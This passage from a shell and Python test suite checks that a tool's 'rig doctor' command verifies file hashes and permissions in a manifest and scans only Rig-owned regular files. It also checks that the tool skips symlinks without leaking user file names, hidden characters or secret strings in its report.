for rel, owner in ((".claude/commands/rig-user.md", "user"),
                   (".claude/commands/rig-link.md", "rig"),
                   (".claude/hooks/pre-tool.sh", "rig")):
    path = root / rel
    entries[rel] = {
        "owner": owner,
        "sha256": hashlib.sha256(path.read_bytes()).hexdigest(),
        "mode": format(stat.S_IMODE(path.stat().st_mode), "o"),
    }
(root / ".rig/memory/.rig-manifest.json").write_text(
    json.dumps({"schema_version": 1, "entries": entries}))
PY

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]  # manifest_mode_hash refuses the Rig-owned symlink
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "untrusted_content_hygiene")
assert item["state"] == "pass" and item["ok"] is True, item
detail = item["detail"]
assert "scanned 1 Rig-owned regular UTF-8 files" in detail, detail
assert "skipped 1 symlink" in detail, detail
assert "U+200B" not in detail, detail
assert "rig-user.md" not in detail and "rig-link.md" not in detail, detail
assert "symlink secret" not in detail and "user secret" not in detail, detail
'
}
